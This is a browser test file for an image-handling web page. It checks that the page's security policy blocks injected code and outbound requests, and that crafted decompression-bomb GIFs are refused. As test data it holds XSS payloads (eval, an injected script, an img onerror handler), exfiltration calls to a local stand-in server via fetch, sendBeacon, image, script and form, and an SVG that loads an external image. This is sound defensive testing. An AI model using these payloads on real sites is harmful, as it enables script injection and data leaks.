// Nothing gets in, and nothing gets out.

import { afterAll, beforeAll, expect, test } from "bun:test";
import { add, inBrowsers } from "./browser";
import { fakeGIF, screenshot, sticker } from "./images";

let outside: ReturnType<typeof Bun.serve>;
const reached: string[] = [];
beforeAll(() => {
    outside = Bun.serve({
        port: 0,
        hostname: "127.0.0.1",
        fetch(r) {
            reached.push(new URL(r.url).pathname);
            return new Response("", { headers: { "access-control-allow-origin": "*" } });
        },
    });
});
afterAll(() => outside.stop(true));

inBrowsers("built", (kit) => {
    test("the page can't run injected code or contact other servers", async () => {
        const context = await kit.browser.newContext();
        const page = await context.newPage(); // not kit.open: this is meant to cause errors
        await page.goto(kit.url);
        // From timers, as the test tool's own code is let past the policy.
        await page.evaluate((to) => {
            const attempts = [
                () => new Function("window.ran = 'eval'")(),
                () => {
                    const s = document.createElement("script");
                    s.textContent = "window.ran = 'inline script'";
                    document.head.append(s);
                },
                () => (document.body.appendChild(document.createElement("p")).innerHTML = "<img src=x onerror=\"window.ran='handler'\">"),
                () => fetch(`${to}fetch`).catch(() => {}),
                () => navigator.sendBeacon(`${to}beacon`, "x"),
                () => (new Image().src = `${to}image`),
                () => (document.head.appendChild(document.createElement("script")).src = `${to}script`),
                () => {
                    const f = document.createElement("form");
                    Object.assign(f, { action: `${to}form`, method: "post", target: "_blank" });
                    document.body.append(f);
                    f.submit();
                },
            ];
            for (const a of attempts) setTimeout(a, 0);
        }, outside.url.href);
        await page.waitForTimeout(800);
        expect(await page.evaluate("window.ran")).toBeUndefined();
        expect(reached).toEqual([]);
    });

    test("an image can't contact other servers", async () => {
        const page = await kit.open();
        const svg = `<svg xmlns="http://www.w3.org/2000/svg" width="9" height="9"><image href="${outside.url}leak.png" width="9" height="9"/></svg>`;
        await add(page, "a.svg", Buffer.from(svg));
        await page.waitForTimeout(300);
        expect(reached).toEqual([]);
    });

    const hostile = {
        "a code size that would hang it": fakeGIF(10, 10, Array(3).fill([10, 10, 30, Array(40).fill(1)])),
        "3 GB of frames in 200 bytes": fakeGIF(20, 20, Array(8).fill([20000, 20000, 2, [0x84, 0x51]])),
        "an enormous canvas": fakeGIF(65535, 65535, Array(2).fill([1, 1, 2, [0x84, 0x51]])),
        "no size at all": fakeGIF(0, 0, Array(2).fill([0, 0, 2, [0x84, 0x51]])),
    };
    for (const [what, data] of Object.entries(hostile)) {
        test(`a GIF with ${what} is refused, and the next image works`, async () => {
            const page = await kit.open();
            const start = performance.now();
            await page.setInputFiles("#file", { name: "a.gif", mimeType: "image/gif", buffer: data });
            await page.waitForFunction(() => document.getElementById("error")!.textContent!.startsWith("Couldn't open"));
            expect(performance.now() - start).toBeLessThan(1500);
            await add(page, "a.png", screenshot);
        });
    }

    test("a PNG called .gif still opens", async () => {
        await add(await kit.open(), "a.gif", sticker);
    });
});
